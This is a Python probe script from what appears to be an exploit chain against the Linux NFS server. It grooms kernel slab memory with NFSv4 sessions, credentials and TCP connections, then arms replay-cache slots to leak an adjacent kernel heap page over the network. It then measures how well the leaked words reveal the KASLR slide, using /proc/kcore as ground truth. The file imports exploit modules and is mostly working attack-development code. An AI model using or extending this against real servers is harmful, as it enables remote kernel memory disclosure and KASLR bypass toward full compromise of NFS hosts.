#!/usr/bin/env python3
"""tf2_probe.py -- INSTRUMENT: what is physically in the victim's page+1, and
which of those words can vote the KASLR slide from the wire?

One "victim" = a 42-slot dedicated session (kmalloc-96 slots, one page), primed
with AUTH_UNIX 14-gid creds (42 kmalloc-64 group_infos), discovered, then armed
at up to four anchors; every anchor yields the 4096-byte wire window (the blob)
AND the true page+1 read from /proc/kcore (instrument only).

Per victim the JSONL records

  p1.cache / p1.inuse / p1.objects   the slab cache of page+1 (struct page)
  p1.core / module / heap / zero     qword classes over the whole page+1
  p1.core_words[]                    every pass-1 kernel-text word: page offset,
                                     value, matching symbols, implied slides
  p1.conn_cb / p1.gid_hits           is it a conn page / a group_info page
  win.page1_bytes                    bytes of the victim page still in the blob
  win.vis_core                       core words of page+1 visible in that blob
  vote_<rule>                        what tf2_slide.py says on the blob

Usage (guest, root):
  sudo -n python3 tf2_probe.py 10.0.3.50 2049 base 20
  sudo -n TF2_VARIANTS=base,conn64_after TF2_N=40 python3 tf2_probe.py ...
Knobs: TF2_VARIANTS, TF2_N, FILL, GUARD, SAC, TF2_ANCHORS (0xf60,0x6c0,0xde0),
       TF2_NCONN (64), TF2_RAW (raw dump directory), TF2_JSONL, BOOT_ID.
Nothing here decides anything from kcore; kcore/kallsyms only *score* the wire.
"""
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (HERE, ROOT):
    if _p not in sys.path:
        sys.path.insert(0, _p)

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
VARIANTS = [v for v in (sys.argv[3] if len(sys.argv) > 3 else
                        os.environ.get("TF2_VARIANTS", "base")).split(",") if v]
N = int(sys.argv[4] if len(sys.argv) > 4 else os.environ.get("TF2_N", "20"))
FILL = int(os.environ.get("FILL", "512"))
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
NCONN = int(os.environ.get("TF2_NCONN", "64"))
ANCHORS = [int(x, 0) for x in os.environ.get(
    "TF2_ANCHORS", "0xf60,0x6c0,0xde0").split(",")]
DISCOVER = os.environ.get("TF2_DISCOVER", "pair")   # pair|full
WARM = int(os.environ.get("TF2_WARM", "0"))          # unprimed 42-slot sessions
MAX_SEC = float(os.environ.get("TF2_MAX_SEC", "0"))  # 0 = no limit
RESUME = os.environ.get("TF2_RESUME", "0") not in ("0", "no", "false")
RAW = os.environ.get("TF2_RAW", os.path.join(HERE, "tf2_raw"))
BOOT_ID = os.environ.get("BOOT_ID", "b%d" % int(time.time()))
JSONL = os.environ.get("TF2_JSONL", os.path.join(HERE, "tf2_probe_%s.jsonl" % BOOT_ID))
SLOTS = 42
CN = 0x40
C64_FREEPTR = 0x20
OOB = 0x47
SLOT_SIZE = 0x48
T0 = time.time()

# ------------------------------------------------------- instrument (pre-hook)
KC_FD = open(os.environ.get("KC_PATH", "/proc/kcore"), "rb", buffering=0)
SYMS = {}
for _line in open("/proc/kallsyms"):
    _p = _line.split()
    if len(_p) >= 3:
        SYMS[_p[2]] = int(_p[0], 16)

import chain2 as C2                                              # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import zf_exploit3 as Z                                          # noqa: E402
import zf_exploit5 as Z5                                         # noqa: E402
import tf2_slide as T                                            # noqa: E402

KTEXT = T.KTEXT
TRUTH_SLIDE = SYMS["_text"] - KTEXT
CONN_LOST = SYMS.get("nfsd4_conn_lost")
MOD_LO, MOD_HI = T.WIN[1], 0xffffffffc3800000


def log(msg=""):
    print("%7.2fs %s" % (time.time() - T0, msg), flush=True)


def rec(kind, **kw):
    d = dict(kind=kind, t=round(time.time() - T0, 3), boot=BOOT_ID)
    d.update(kw)
    with open(JSONL, "a") as fh:
        fh.write(json.dumps(d, sort_keys=True, default=str) + "\n")
    log("[J] " + json.dumps(d, sort_keys=True, default=str)[:3000])
    return d


def hx(v):
    return None if v is None else "%#x" % v


def _kc_segs(fh):
    hdr = fh.read(64)
    if hdr[:4] != b"\x7fELF":
        raise RuntimeError("not an ELF core")
    phoff = struct.unpack_from("<Q", hdr, 0x20)[0]
    phes = struct.unpack_from("<H", hdr, 0x36)[0]
    phnum = struct.unpack_from("<H", hdr, 0x38)[0]
    out = []
    for i in range(phnum):
        fh.seek(phoff + i * phes)
        ph = fh.read(phes)
        if struct.unpack_from("<I", ph, 0)[0] != 1:
            continue
        out.append((struct.unpack_from("<Q", ph, 0x10)[0],
                    struct.unpack_from("<Q", ph, 0x10)[0]
                    + struct.unpack_from("<Q", ph, 0x28 if phes >= 56 else 0x20)[0],
                    struct.unpack_from("<Q", ph, 0x08)[0]))
    return out


SEGS = _kc_segs(KC_FD)


def kread(addr, n):
    for lo, hi, off in SEGS:
        if lo <= addr and addr + n <= hi:
            KC_FD.seek(off + (addr - lo))
            return KC_FD.read(n)
    raise ValueError("no PT_LOAD for %#x (%d B)" % (addr, n))


def kq(addr, off=0):
    return struct.unpack("<Q", kread(addr + off, 8))[0]


class KC:
    def __init__(self):
        self.pageoff = kq(SYMS["page_offset_base"])
        self.vmemmap = kq(SYMS["vmemmap_base"])
        self.dm_hi = self.pageoff + 0x120000000
        self._near = {}
        self._cache = {}

    def read(self, a, n):
        return kread(a, n)

    def q(self, a, o=0):
        return kq(a, o)

    def canon(self, p):
        return p is not None and self.pageoff <= p < self.dm_hi and p % 8 == 0

    def page(self, va):
        pfn = (va - self.pageoff) >> 12
        hdr = self.read(self.vmemmap + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(flags=struct.unpack_from("<Q", hdr, 0)[0],
                    pg_slab=bool(struct.unpack_from("<Q", hdr, 0)[0] & (1 << 9)),
                    cache=struct.unpack_from("<Q", hdr, 0x18)[0],
                    freelist=struct.unpack_from("<Q", hdr, 0x20)[0],
                    inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                    frozen=(u >> 31) & 1)

    def cname(self, cache):
        if not cache:
            return None
        if cache in self._cache:
            return self._cache[cache]
        name = None
        if self.pageoff <= cache < self.dm_hi:
            for off in range(0, 0x1a0, 8):
                try:
                    q = self.q(cache, off)
                    # a cache name is a string literal in core or module rodata
                    if not (0xffffffff80000000 <= q < 0xffffffffc3800000):
                        continue
                    s = self.read(q, 24)
                except (ValueError, OSError):
                    break
                if s and all(32 <= c < 127 for c in s.rstrip(b"\0")):
                    txt = s.split(b"\0")[0].decode()
                    if len(txt) > 3 and (txt.startswith(
                            ("kmalloc", "kmem_cache", "dma-kmalloc", "filp",
                             "dentry", "inode", "sock_inode", "nfsd"))):
                        name = txt
                        break
        self._cache[cache] = name
        return name

    def slots(self, sid):
        sess = self._near.get(sid)
        if sess is None:
            sess = _find_session(self, sid)
            if sess is None:
                return None
            self._near[sid] = sess
        return [P.slot_addr(self, sess, i) for i in range(SLOTS)]


def ram_span():
    """(page_offset_base, bytes of real RAM) from /proc/zoneinfo -- searching
    the whole 128 GiB direct-map PT_LOAD costs ~27 s per victim, the populated
    part is 4 GiB."""
    zones = []
    for line in open("/proc/zoneinfo"):
        line = line.strip()
        if line.startswith("Node"):
            zones.append(dict(start=0, span=0))
        elif line.startswith("start_pfn") and zones:
            zones[-1]["start"] = int(line.split()[1])
        elif line.startswith("spanned") and zones:
            zones[-1]["span"] = int(line.split()[1])
    hi = max((z["start"] + z["span"]) for z in zones) if zones else 0
    return hi << 12


RAM_BYTES = ram_span()


def _find_session(kc, sid, chunk=1 << 25):
    """Top-down scan of the *populated* direct map (fresh allocations live at
    the high end), so a session is usually found in the first few chunks."""
    lo = kc.pageoff
    hi = lo + RAM_BYTES
    addr = hi
    while addr > lo:
        n = min(chunk, addr - lo)
        base = addr - n
        for seg_lo, seg_hi, seg_off in SEGS:
            if seg_lo <= base and base + n <= seg_hi:
                KC_FD.seek(seg_off + (base - seg_lo))
                break
        else:
            addr = base
            continue
        try:
            data = KC_FD.read(n)
        except OSError:
            addr = base
            continue
        pos = len(data)
        while True:
            i = data.rfind(sid, 0, pos)
            if i < 0:
                break
            cand = base + i - 56
            if cand >= 0xffff800000000000:
                try:
                    sl = [kq(cand + 176 + 8 * k) for k in range(SLOTS)]
                except ValueError:
                    sl = []
                if sl and all(sl) and len({a & ~0xFFF for a in sl}) <= 2:
                    return cand
            pos = i + 1
        addr = base
    return None


# ------------------------------------------------------------- page analysis
def word_class(q):
    if q == 0:
        return "zero"
    if T.WIN[0] <= q < MOD_LO:
        return "core"
    if MOD_LO <= q < MOD_HI:
        return "module"
    if q >> 47 == 0x1ffff:
        return "heap"
    return "other"


BUCKETS = T.S2._buckets()


def annotate(off, q):
    """[{off, slide, sym}] -- every symbol start that this qword can vote."""
    t = q - KTEXT
    if t < 0:
        return []
    bucket = BUCKETS.get(t % T.KSTEP)
    if not bucket:
        return []
    i = T._bisect(bucket, t)
    j = T._bisect(bucket, t - T.SLIDE_MAX)
    return [dict(off=o, slide=t - o, sym=T._sym_name(o)) for o in bucket[j:i]]


def text_words(buf, base_off=0):
    """Every qword of buf that lies in the pass-1 kernel image window, with the
    symbol offsets it matches and the slides it votes for."""
    out = []
    for o in range(0, len(buf) - 7, 8):
        q = struct.unpack_from("<Q", buf, o)[0]
        if not (T.WIN[0] <= q < MOD_LO):
            continue
        ann = annotate(o, q)
        slides = sorted({a["slide"] for a in ann})
        out.append(dict(off=base_off + o, val="%#x" % q,
                        n_cand=len(ann),
                        truth=TRUTH_SLIDE in slides,
                        sym=[a["sym"] for a in ann if a["slide"] == TRUTH_SLIDE][:4],
                        n_truth=sum(1 for a in ann if a["slide"] == TRUTH_SLIDE),
                        n_slides=len(slides)))
    return out


def classify_page(buf, kc, va, gid_set):
    """What is this page?  Cache name, object shape, word classes, text words."""
    pg = kc.page(va)
    out = dict(cache=kc.cname(pg["cache"]), inuse=pg["inuse"],
               objects=pg["objects"], frozen=pg["frozen"], pg_slab=pg["pg_slab"],
               flags="%#x" % pg["flags"])
    cls = dict(core=0, module=0, heap=0, zero=0, other=0)
    for o in range(0, 0xFF8, 8):
        cls[word_class(struct.unpack_from("<Q", buf, o)[0])] += 1
    out.update(cls)
    out["core_words"] = text_words(buf)
    out["conn_cb"] = sum(1 for o in range(0x28, 0x1000, CN)
                         if struct.unpack_from("<Q", buf, o)[0] == CONN_LOST)
    out["conn_cb_any"] = sum(1 for o in range(0, 0xFF8, 8)
                             if word_class(struct.unpack_from("<Q", buf, o)[0])
                             == "module")
    if gid_set:
        seen = set()
        for o in range(0, 0xFFC, 4):
            v = struct.unpack_from("<I", buf, o)[0]
            if v in gid_set:
                seen.add(v)
        out["gid_hits"] = len(seen)
    out["zero_page"] = all(b == 0 for b in buf)
    out["head"] = buf[:64].hex()
    return out


def save_raw(tag, data):
    os.makedirs(RAW, exist_ok=True)
    path = os.path.join(RAW, "%s_%s.bin" % (BOOT_ID, tag))
    with open(path, "wb") as fh:
        fh.write(data)
    return path


# ------------------------------------------------------------------ wire bits
def replay_window(ch, sid, t, label="win"):
    st, body, full = ch.cn.sequence(sid, Z.MARKSEQ, 1, t, cred=None, label=label)
    if st == Z.E_MISORDERED:
        st, body, full = ch.cn.sequence(sid, 0, 1, t, label=label)
    if st != Z.E_REPLAY_CACHE or len(full) < Z.BLOB_MIN:
        raise Z.Abort("%s: status %s, %d B" % (label, Z.status_name(st), len(full)))
    shift = 80
    blob = full[shift:shift + Z.BLOB_LEN]
    return (blob if len(blob) == Z.BLOB_LEN else full[:Z.BLOB_LEN]), full


def calibrate(full, kc, base, ot, span=200):
    mem = kc.read(base + ot + OOB, 0x1000 - ot - OOB)
    best = (-1, -1)
    for sh in range(0, min(span, len(full))):
        if sh + len(mem) > len(full):
            break
        n = sum(1 for x, y in zip(full[sh:sh + len(mem)], mem) if x == y)
        if n > best[1]:
            best = (sh, n)
    return dict(shift=best[0], exact=best[1], span=len(mem),
                frac=round(best[1] / max(1, len(mem)), 4), reply=len(full))


def pair_for(ch, sid, amap, ot):
    t = amap["idx"].get(ot)
    w = amap["idx"].get(ot - 0x60)
    if t is None or w is None:
        return None, None
    if ch.succ_of(sid).get(w) != t:
        if ch.discover_pair(sid, w, SLOTS) is None:
            return w, None
    return w, t


# -------------------------------------------------------------------- variant
def raw_conns(n):
    """n bare TCP connections to :2049, kept open.  The accepted socket
    allocates the server-side socket_alloc + tcp_sock pages (core-kernel ops
    pointers) -- no RPC byte is sent."""
    import socket as _s
    out = []
    for _ in range(int(n)):
        try:
            out.append(_s.create_connection((HOST, PORT), timeout=2))
        except OSError:
            break
    time.sleep(0.15)
    return out


def do_groom(ch, variant, sid, base_socks):
    """Variant-specific allocations.  Returns (n_conns, closed, socks)."""
    made, closed, socks = 0, False, []
    n = NCONN
    if "preconn" in variant:
        pre = ch.groom("conns", conns=n)
        log("[V] %s: PRE groom, %d conn(s) already bound before CREATE_SESSION"
            % (variant, pre))
    if "sock" in variant:
        socks = raw_conns(int(os.environ.get("TF2_NSOCK", "32")))
        log("[V] %s: %d bare TCP connection(s) after CREATE_SESSION"
            % (variant, len(socks)))
    if "conn64_after" in variant:
        made = ch.bind_conns(sid, n)
        log("[V] %s: %d/%d conn(s) allocated right after CREATE_SESSION"
            % (variant, made, n))
    if "conn64_close" in variant:
        ch.drop_groom(base_socks)
        closed = True
        log("[V] %s: client sockets closed (conns freed, callback at +0x28 kept)"
            % variant)
    return made, closed, socks


def victim_round(ch, kc, variant, i, truth):
    base_socks = len(ch.socks)
    sid = None
    vrec = dict(variant=variant, i=i)
    try:
        sid, cached, reqs = ch.new_slot_session(ch.p.maxresp_cached, SLOTS,
                                               "t2_" + variant)
        vrec.update(cached=cached, reqs=reqs)
        made, closed, socks = do_groom(ch, variant, sid, base_socks)
        vrec.update(conns=made, closed=closed, socks=len(socks))
        ident = ch.new_ident("t2%s%02d" % (variant[:3], i))
        Z.assert_unique_identities(ch.idents + [ident])
        ch.idents.append(ident)
        if "null" in variant:
            # TF-D's PRIME=null: AUTH_NULL, so this groom allocates NO
            # group_info and the kmalloc-64 cache is only touched by conns.
            primed = ch.prime_null(sid, SLOTS)
        else:
            primed = ch.prime_victim(sid, SLOTS, ident)
        succ = {k: None for k in range(SLOTS)}
        ch.succm[sid] = succ
        ch.pairs[sid] = []
        if DISCOVER == "full":
            # the remote path: mark every candidate (42 x 43 RPC, ~17 s)
            found = ch.discover(sid, SLOTS, succ)
        else:
            found = 0
        ch.reprime_all(sid, ident, SLOTS)
        bad = sorted(ch.foreign.get(sid, ())) + sorted(ch.veto.get(sid, ()))
        vrec.update(veto=len(ch.veto.get(sid, ())),
                    foreign=len(ch.foreign.get(sid, ())))
        if bad:
            log("[!] victim %s: %d unsafe writer(s) %s -- page not fully ours"
                % (sid.hex()[:8], len(bad), bad[:6]))
        addrs = kc.slots(sid)
        if not addrs:
            rec("victim", ok=False, why="session not found in kcore", **vrec)
            return
        base = addrs[0] & ~0xFFF
        offs = {k: a - base for k, a in enumerate(addrs)}
        idx = {o: k for k, o in offs.items()}
        single = len({a & ~0xFFF for a in addrs}) == 1
        vrec.update(sid=sid.hex(), primed=primed, pairs=found, single_page=single,
                    base=hx(base), offsets=sorted(hx(o) for o in offs.values()),
                    page_self=classify_page(kc.read(base, 0x1000), kc, base,
                                           set()))
        gid_set = set()
        try:
            for k in range(SLOTS):
                gid_set.update(ident.gids(k))
        except Exception:                                          # noqa: BLE001
            pass
        p1buf = kc.read(base + 0x1000, 0x1000)
        vrec["p1"] = classify_page(p1buf, kc, base + 0x1000, gid_set)
        vrec["p1"]["page_path"] = save_raw("%s_v%02d_p1" % (variant, i), p1buf)
        # where did the useful page go?  neighbour slab caches, -4..+4 pages
        nb = []
        for d in range(-4, 5):
            va = base + 0x1000 * d
            if va < 0xffff800000000000:
                continue
            try:
                pg = kc.page(va)
                buf = kc.read(va, 0x1000)
            except (ValueError, OSError):
                nb.append(dict(d=d, err="unreadable"))
                continue
            cw = sum(1 for o in range(0, 0xFF8, 8)
                     if T.WIN[0] <= struct.unpack_from("<Q", buf, o)[0] < MOD_LO)
            nb.append(dict(d=d, cache=kc.cname(pg["cache"]),
                           slab=pg["pg_slab"], inuse=pg["inuse"],
                           objects=pg["objects"], core=cw))
        vrec["nb"] = nb
        rec("victim", ok=True, **vrec)
        amap = dict(base=base, idx=idx, off=offs)
        for ot in ANCHORS:
            w, t = pair_for(ch, sid, amap, ot)
            if t is None:
                rec("win", variant=variant, i=i, anchor=hx(ot), ok=False,
                    why="no pair")
                continue
            try:
                ch.arm_candidate(sid, w)
            except (Z.Abort, C2.Refuse) as exc:
                rec("win", variant=variant, i=i, anchor=hx(ot), ok=False,
                    why="arm: %s" % exc)
                continue
            try:
                blob, full = replay_window(ch, sid, t, label="t2%02d" % i)
            except Z.Abort as exc:
                rec("win", variant=variant, i=i, anchor=hx(ot), ok=False,
                    why=str(exc))
                continue
            cal = calibrate(full, kc, base, ot)
            pend = 0x1000 - ot - OOB
            p1v = blob[pend:] if pend < len(blob) else b""
            try:
                fresh = kc.read(base + 0x1000, 0x1000)
                fpg = kc.page(base + 0x1000)
                fresh_cache = kc.cname(fpg["cache"])
                fresh_core = sum(1 for o in range(0, 0xFF8, 8)
                                 if T.WIN[0] <= struct.unpack_from(
                                     "<Q", fresh, o)[0] < MOD_LO)
            except (ValueError, OSError):
                fresh, fresh_cache, fresh_core = b"", None, -1
            eq = sum(1 for x, y in zip(p1v, p1buf) if x == y)
            eq_fresh = sum(1 for x, y in zip(p1v, fresh) if x == y)
            core_in_blob = [d for d in vrec["p1"]["core_words"]
                            if 0 <= d["off"] - pend < len(blob)]
            wrec = dict(variant=variant, i=i, anchor=hx(ot), ok=True,
                        w=w, t=t, blob=len(blob), shift=cal["shift"],
                        shift_exact=cal["exact"], shift_frac=cal["frac"],
                        page1_bytes=pend, page1_in_window=len(p1v),
                        page1_exact=eq,
                        page1_frac=round(eq / max(1, len(p1v)), 3),
                        p1_fresh_frac=round(eq_fresh / max(1, len(p1v)), 3),
                        p1_fresh_cache=fresh_cache,
                        p1_fresh_core=fresh_core,
                        truth_slide=hx(TRUTH_SLIDE),
                        p1_cache=vrec["p1"]["cache"],
                        p1_conn_cb=vrec["p1"]["conn_cb"],
                        vis_core=len(core_in_blob),
                        vis_core_offs=[d["off"] - pend for d in core_in_blob],
                        blob_path=save_raw("%s_v%02d_a%x" % (variant, i, ot),
                                           blob),
                        blob_head=blob[:32].hex(),
                        blob_cls=T.classify_words(blob))
            for rule in ("r2x2", "r3x3", "r4x3", "r4x4", "r6x3", "shape"):
                acc, info = T.vote(blob, rule=rule)
                wrec["vote_" + rule] = dict(
                    accept=acc, slide=hx(info.get("slide")),
                    hits=info.get("hits"), second=info.get("second"),
                    distinct=info.get("distinct"), n_words=info.get("n_words"),
                    truth=(info.get("slide") == TRUTH_SLIDE),
                    reason=info.get("reason"))
            rec("win", **wrec)
    except Exception as exc:                                       # noqa: BLE001
        import traceback
        traceback.print_exc()
        rec("abort", variant=variant, i=i, error=repr(exc))
    finally:
        try:
            if sid is not None:
                ch.disarm_sid(sid)
        except Exception:                                          # noqa: BLE001
            pass
        ch.armed, ch.armed_at = None, None
        ch.drop_groom(base_socks)
        for sk in (locals().get("socks") or []):
            try:
                sk.close()
            except OSError:
                pass


def negctrl(kc):
    """False-accept control: real memory pages, slab pages, page-shifted
    windows and synthetic worst-case buffers.  No RPC, no decision."""
    import random
    rnd = random.Random(int(os.environ.get("TF2_SEED", "1234")))
    zones = []
    name = None
    for line in open("/proc/zoneinfo"):
        line = line.strip()
        if line.startswith("Node"):
            zones.append(dict(name=line.split("zone")[1].strip(), start=0,
                              span=0))
        elif line.startswith("start_pfn") and zones:
            zones[-1]["start"] = int(line.split()[1])
        elif line.startswith("spanned") and zones:
            zones[-1]["span"] = int(line.split()[1])
    spans = [(z["start"], z["span"]) for z in zones if z["span"]]
    npages = int(os.environ.get("TF2_NPAGES", "2500"))
    nslab = int(os.environ.get("TF2_NSLAB", "600"))
    nsyn = int(os.environ.get("TF2_NSYN", "2000"))
    rec("neg_env", zones=spans, npages=npages, nslab=nslab, nsyn=nsyn,
        text="%#x" % SYMS["_text"], slide="%#x" % TRUTH_SLIDE)

    def run(tag, blob, extra=None):
        out = dict(rec=tag, truth_slide=hx(TRUTH_SLIDE), cls=T.classify_words(blob))
        if extra:
            out.update(extra)
        for rule in ("r2x2", "r3x3", "r4x3", "r4x4", "r6x3", "shape"):
            acc, info = T.vote(blob, rule=rule)
            out[rule] = dict(accept=acc, slide=hx(info.get("slide")),
                             correct=(acc and info.get("slide") == TRUTH_SLIDE),
                             wrong=(acc and info.get("slide") != TRUTH_SLIDE),
                             hits=info.get("hits"), second=info.get("second"),
                             distinct=info.get("distinct"))
        return out

    k = 0
    while k < npages:
        zs, zsp = rnd.choice(spans)
        pfn = zs + rnd.randrange(zsp)
        va = kc.pageoff + (pfn << 12)
        try:
            buf = kc.read(va, 0x1000)
        except (ValueError, OSError):
            continue
        k += 1
        o = run("randpage", buf, extra=dict(pfn=pfn))
        if any(o[r]["accept"] for r in ("r2x2", "r3x3", "r4x3", "r4x4", "shape")):
            o["path"] = save_raw("neg_rand_%05d" % k, buf)
        rec("neg", **o)

    k = 0
    tries = 0
    while k < nslab and tries < 60 * nslab:
        tries += 1
        zs, zsp = rnd.choice(spans)
        pfn = zs + rnd.randrange(zsp)
        va = kc.pageoff + (pfn << 12)
        try:
            pg = kc.page(va)
            if not pg["pg_slab"]:
                continue
            buf = kc.read(va, 0x1000)
        except (ValueError, OSError):
            continue
        k += 1
        o = run("slabpage", buf, extra=dict(pfn=pfn,
                                           cache=kc.cname(pg["cache"]),
                                           inuse=pg["inuse"],
                                           objects=pg["objects"]))
        if any(o[r]["accept"] for r in ("r2x2", "r3x3", "r4x3", "r4x4", "shape")):
            o["path"] = save_raw("neg_slab_%05d" % k, buf)
        rec("neg", **o)

    # synthetic worst case: 4096 B of uniform canonical words (kernel window)
    lo, hi = T.WIN[0], T.WIN[1]
    for k in range(nsyn):
        blob = b"".join(struct.pack("<Q", rnd.randrange(lo, hi) & ~0xfff)
                        for _ in range(512))
        o = run("synthetic", blob)
        rec("neg", **o)
    rec("neg_done")
    return 0


def main():
    global BOOT_ID
    mode = os.environ.get("TF2_MODE", "scan")
    # a boot id must be unique per process+boot: the same driver id is reused
    # after every reconciler kill, so tag it with this boot's KASLR slide.
    BOOT_ID = "%s-%x" % (BOOT_ID, TRUTH_SLIDE & 0xffffffff)
    kc = KC()
    if mode == "negctrl":
        rec("env", mode=mode, text="%#x" % SYMS["_text"],
            slide="%#x" % TRUTH_SLIDE, page_offset_base=hx(kc.pageoff))
        return negctrl(kc)
    log("[*] tf2_probe variants=%s N=%d fill=%d guard=%s sac=%s nconn=%d "
        "anchors=%s truth _text=%#x slide=%#x conn_lost=%#x"
        % (VARIANTS, N, FILL, GUARD, SAC, NCONN, [hx(a) for a in ANCHORS],
           SYMS["_text"], TRUTH_SLIDE, CONN_LOST or 0))
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=16,
                      nfsd_threads=256, temp_conn_cap=20)
    ch = Z5.SafeChain(p, log=log, fill=FILL, sacrifice=SAC, guard=GUARD)
    rec("env", host=HOST, port=PORT, variants=VARIANTS, n=N, fill=FILL, warm=WARM,
        guard=GUARD, sac=SAC, nconn=NCONN, anchors=[hx(a) for a in ANCHORS],
        text="%#x" % SYMS["_text"], slide="%#x" % TRUTH_SLIDE,
        conn_lost=hx(CONN_LOST), page_offset_base=hx(kc.pageoff),
        vmemmap_base=hx(kc.vmemmap))
    rc = 0
    try:
        ch.p0()
        if WARM:
            t0 = time.time()
            for k in range(WARM):
                ch.cn.create_session(ch.p.maxresp_cached, SLOTS, "warm%02d" % k)
            log("[W] warm cache: %d x %d-slot session(s) in %.2fs"
                % (WARM, SLOTS, time.time() - t0))
            rec("warm", sessions=WARM, seconds=round(time.time() - t0, 2))
        if FILL:
            ch.fill96(why="tf2 probe")
        done = set()
        if RESUME:
            try:
                for _l in open(JSONL):
                    _d = json.loads(_l)
                    if _d.get("kind") == "victim" and _d.get("ok"):
                        done.add((_d["variant"], _d["i"]))
            except OSError:
                pass
            log("[*] resume: %d victim(s) already recorded" % len(done))
        for variant in VARIANTS:
            for i in range(N):
                if (variant, i) in done:
                    continue
                if MAX_SEC and time.time() - T0 > MAX_SEC:
                    log("[*] time budget %.0fs reached: stopping cleanly"
                        % MAX_SEC)
                    rec("budget", elapsed=round(time.time() - T0, 1))
                    return 0
                victim_round(ch, kc, variant, i, TRUTH_SLIDE)
                try:
                    ch.gate_budget()
                except Exception:                                  # noqa: BLE001
                    pass
    except Exception as exc:                                       # noqa: BLE001
        import traceback
        traceback.print_exc()
        rec("fatal", error=repr(exc))
        rc = 1
    finally:
        rec("done", rc=rc, rpc=ch.rd.get("rpc"), arms=ch.arms,
            marks=ch.marks, jsonl=JSONL)
    return rc


if __name__ == "__main__":
    sys.exit(main())
